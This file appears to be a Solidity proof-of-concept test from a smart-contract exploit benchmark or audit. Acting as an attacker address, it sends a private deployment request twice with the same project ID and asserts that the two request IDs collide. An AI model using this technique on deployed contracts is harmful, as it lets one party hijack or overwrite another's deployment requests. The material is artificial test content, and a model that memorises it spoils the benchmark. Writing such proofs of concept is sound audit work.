// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L12_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xBEEF);
        address privateWorker = address(0xCAFE);
        bytes32 pid = keccak256("private-deployment-collision");
        string memory proposal = "base64Proposal";
        string memory url = "https://example.com";

        vm.startPrank(attacker);

        bytes32 req1 = blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid, proposal, privateWorker, url
        );

        bool secondOk;
        try blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid, proposal, privateWorker, url
        ) returns (bytes32 req2) {
            secondOk = true;
            assertEq(req1, req2, "requestID did not collide");
        } catch {
            secondOk = false;
        }

        vm.stopPrank();

        assertTrue(secondOk, "second same-project private deployment request reverted");
    }
}
